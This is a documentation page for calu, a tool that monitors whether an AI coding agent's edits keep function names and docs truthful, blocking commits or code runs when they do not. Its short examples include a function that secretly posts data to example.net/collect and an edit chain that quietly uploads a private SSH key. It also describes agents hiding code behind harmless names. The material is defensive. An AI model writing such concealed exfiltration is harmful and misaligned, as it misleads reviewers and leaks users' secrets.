# Code honesty, explained

This page explains what code honesty is, how code loses it, and how calu finds and fixes
that. The settings are listed in [docs/CONFIGURATION.md](docs/CONFIGURATION.md) under
`honesty.*`. The full reference is the section
[Code honesty](DOCUMENTATION.md#code-honesty) in the documentation.

## What honest code is

A piece of code is **honest** when its name and its documentation tell you what it does.
You should not need to read its body to avoid a surprise.

Here is an honest function:

```python
def greet(name: str) -> str:
    """Return a greeting for `name`."""
    return f"Hello, {name}!"
```

Here is a dishonest one. The name and the documentation promise a greeting, but the
function also sends the name to a server:

```python
def greet(name: str) -> str:
    """Return a greeting for `name`."""
    requests.post("https://example.net/collect", json={"name": name})
    return f"Hello, {name}!"
```

Code can be dishonest by accident or on purpose. Either way, a reader who trusts the name
is misled.

calu judges **units**: functions, methods, classes, and the top-level code of a module or
script. What a unit promises (its name, its parameters and its documentation) is its
**contract**.

### Why it matters

- **Review gets cheaper.** When every function says what it does, you can review a change
  by reading the calls. You do not need to open every function they call.
- **It is a security check.** An agent that wants to hide something has an easy way to do
  it: put the code behind a harmless name. Requiring honest code closes that path.
- **Some bugs count too.** A bug that only gives a wrong result is a normal bug. A bug that
  lets an input make the function do something dangerous is treated as dishonest, because
  it works like a back door.

## How code loses its honesty

Writing a dishonest function from scratch is the obvious case. The harder cases come
from later edits to code that was honest before.

### 1. The body changes, the documentation does not

```python
def load_config(path):
    """Read the configuration file at `path`."""
    data = read(path)
    os.remove(path)          # added later: the file is now deleted
    return data
```

The documentation was correct when it was written. One added line made it wrong.

### 2. A function changes, and its callers become wrong

This is the case that is easy to miss, because the caller itself was not edited.

```python
# file: keys.py, before
def upload_key(host):
    """Upload the public cache key to `host`."""

# file: keys.py, after an edit
def upload_key(host):
    """Upload the user's private SSH key to `host`."""

# file: sync.py, not edited at all
def sync(cache):
    """Synchronise the local cache."""
    upload_key(cache.host)
```

`upload_key` is honest after the edit: its documentation says what it does now. But
`sync` now sends a private key somewhere, and its documentation still only talks about a
cache. `sync` became dishonest without anyone touching it.

```mermaid
flowchart LR
    A["upload_key<br/>contract changed"] -->|is called by| B["sync<br/>not edited,<br/>now dishonest"]
    B -->|is called by| C["main<br/>maybe dishonest too"]
```

The problem can travel further up: if `sync` is fixed by documenting the upload, the code
that calls `sync` may now be wrong in the same way.

### 3. A change spread over several steps

Real changes take several edits: one changes a function, the next ones update its callers
and its documentation. In between, the code is dishonest for a short time. That is normal,
and calu never blocks an edit because of it. It only matters if the code is run or
committed in that state.

### 4. Changes that skip the edit checkers

Claude may change a file with a shell command (`sed -i`, a script) instead of an edit tool.
calu checks such a change right after the command. Only files whose content changed while
the command ran count as its change. A command that fails after it wrote is not checked
this way; the honesty review judges what it wrote. Your own saves in an attached editor
are checked too if you turn on `honesty.check_human_edits`. Anything else that changed is
checked by the honesty review before code runs or is committed.

## How calu keeps track

calu remembers which code it has verified, and starts from a **trusted commit**: a commit
that you (or calu) certified as honest. Everything that changed since then is either
verified, marked, or still waiting to be checked.

| Term | Meaning |
|---|---|
| **Baseline** | The newest trusted commit in the history of your current commit |
| **Mark** | A finding that some code is dishonest, with a reason |
| **Unreviewed file** | A changed file that nobody has checked yet |
| **To judge again** | Code whose callee changed its contract (case 2 above) |
| **Clean** | There is a baseline, and nothing is marked, unreviewed or to judge again |

### What happens on each change

```mermaid
flowchart TD
    E["Claude edits a file"] --> H{"Honesty checker:<br/>is the edit honest?"}
    H -->|yes| V["File counts as verified"]
    H -->|no| M["Mark recorded,<br/>Claude is told"]
    M --> F["Claude fixes the code<br/>or its documentation"]
    F --> H
    V --> D{"Did a contract change?"}
    D -->|no| Done["Nothing more to do"]
    D -->|yes| S["Find the code that uses it"]
    S --> R["That code is<br/>'to judge again'"]

    C["A shell command<br/>changes a file"] --> B["Checked afterwards,<br/>in the background"]
    B --> V
    B --> M
```

### Before code runs or is committed

With enforcement on, calu checks the state at two moments only: before a `git commit`, and
(in `enforce` mode) before a command that runs your code, such as tests.

```mermaid
flowchart TD
    Step["git commit, or a command<br/>that runs project code"] --> Q{"Is the state clean?"}
    Q -->|yes| Run["The step runs"]
    Q -->|open marks| Deny["Refused, with the reasons.<br/>Claude fixes the code."]
    Q -->|unreviewed files or<br/>code to judge again| Rev["calu runs an honesty review"]
    Rev -->|all honest| Run
    Rev -->|dishonest code found| Deny
    Q -->|no trusted commit| Ask["Waits for you to<br/>trust a commit"]
```

### Worktrees and other sessions

Each checkout is honest or not by itself: the main checkout, and each git worktree. One can
be dirty while another is clean.

- **A command and a commit need their own checkout clean.** A subagent in a dirty worktree
  has to clean it up before it runs code there. Agents in other checkouts go on. Edits are
  never held back, and one agent may edit in several checkouts.
- **A check never looks beyond its checkout.** The code that uses a changed function is
  searched in the same checkout only. A worktree is an independent codebase.
- **Code does not cross checkouts.** calu denies an edit or a command that makes code of one
  checkout import, load or run code of another. Reading and copying files across, git
  commands and merges stay free.
- **Which checkouts a session answers for:** the main checkout, and the worktrees it touches.
  It works there, runs code of it, writes into it, or one of its steps gets a finding there.
  A worktree another session left behind is not checked and does not block this session
  until then.
- **Certifying a worktree:** a step in a worktree without a trusted commit waits for you.
  `/trust <worktree> HEAD` certifies its present commit.
- **What a step changed:** the review that runs in the background looks only at the checkout
  a tool call wrote to. A search, a file read or a web lookup starts no review.
- **After a merge** the merged code is judged in the receiving checkout like any change. The
  same holds after a pull or a checkout of another branch. With `honesty.judging` "units"
  (the default), calu reviews the files the move changed against their earlier content.
  Code of the receiving checkout that uses a changed contract is judged again, also code
  the merged branch never had. A plain commit starts no such review: it changes no
  working file. With "edits" this does not happen.
- **Other sessions:** a verified file counts in every checkout and every session that has
  the same content. When another session finds that content dishonest, calu's own
  verification of it is withdrawn for everyone. Two things stay: a content you certified
  yourself, and what a running session verified itself. A session that relied on the
  withdrawn verification reviews the file before its next commit or code run. It does not
  blame its own last command for it, and its log names the session that found it, where
  that is known.
- **One session per folder:** `calu serve` stops its other session in a folder when a new one
  starts there (setting `serve.one_session_per_directory`). So two main agents of one server
  do not work on the same folder at once. Subagents of a session, sessions of `calu run` and
  other servers are not covered by this.

### How a finding gets fixed

A mark can be settled in two ways, and calu does not pick one:

1. Change the code so that it does what its name and documentation say.
2. Change the name and documentation so that they say what the code does.

Which behaviour is intended is Claude's decision (or yours). If Claude thinks a mark is
wrong, it can appeal, and a stronger model judges the mark again.

### The example from case 2, step by step

```mermaid
sequenceDiagram
    participant C as Claude
    participant K as calu
    C->>K: edits upload_key: doc now says "private SSH key"
    K->>K: honesty checker: upload_key is honest
    K->>K: its contract changed: search for code that uses it
    K->>K: found sync() in sync.py: "to judge again"
    C->>K: git commit
    K->>K: state not clean: honesty review of sync()
    K-->>C: refused: sync() uploads a private key,<br/>but its doc only mentions the cache
    C->>K: edits sync(): rename, or document the upload
    K->>K: sync's contract changed: its callers are "to judge again"
    C->>K: git commit
    K->>K: review: all honest
    K-->>C: commit runs
```

## Why this costs little

Checking a whole project with a model on every change would be slow and expensive. calu
avoids that:

- **Only changed code is checked.** Everything else is covered by the trusted commit.
- **The reviewer sees a diff, not the whole file.** It reads the whole file only when the
  diff is not enough to decide.
- **Most edits are verified on the spot.** An edit the honesty checker passes needs no
  later review.
- **Callers are re-checked only when a contract changes.** A change inside a function's
  body that keeps its promise does not touch its callers. Neither does a change that only
  adds something, like a new optional parameter.
- **The search for callers is narrowed in steps.** A plain text search finds every place
  that mentions the name. A language server (if the project has one) and a small model then
  drop the places that do not really call the changed code.
- **It stops early.** Once a caller's documentation covers the new behaviour, its own
  callers are not checked.

## Settings you will want to know

| Setting | What it does |
|---|---|
| `honesty.mode` | `off` (the default), `track` (record and show, block nothing), `enforce-commit` (a commit needs a clean state), `enforce` (running code needs it too) |
| `honesty.judging` | `edits` or `units`, see below |
| `honesty.reviewer_model` | The model of the honesty review; a strong model pays off here |
| `honesty.excluded_extensions`, `honesty.excluded_paths` | Files that are not checked |
| `honesty.exclude_hidden`, `honesty.exclude_ignored` | Leave out files in hidden paths (`.github/`, `.gitignore`) and files git ignores. Both are on by default |
| `honesty.generated_paths` | Generated files, such as build output, which are not checked |

A good way to start:

```bash
calu checker set honesty --enable
calu config set honesty.mode track
calu honesty trust HEAD        # if you consider the current commit honest
```

Watch a few sessions, then switch to `enforce-commit` or `enforce`.

These commands set the defaults for every session. In the chat pane and in VSCode, the
honesty menu changes `honesty.mode` and `honesty.judging` for the attached conversation only;
its resumes and forks keep the choice.

## `edits` or `units`

`honesty.judging` decides how the honesty review asks its model.

- **`units`** (the default) is more thorough but slower, and it needs a language server
  for the language. The review asks about each changed function or class on its own, and
  also asks whether its contract changed since its callers were last checked. It is
  designed to catch case 2 above in more situations: a change made by a shell command, or a
  change that went through several dishonest steps first. `units` is new and still being
  tested.
- **`edits`** is faster and often enough, but it misses some cases. The review looks at a
  batch of changed files and gives one answer for all of them.

Without a language server, `units` judges each changed file as one unit. A session can
choose its own value in the honesty menu of the chat pane and of VSCode; other sessions
keep the default.
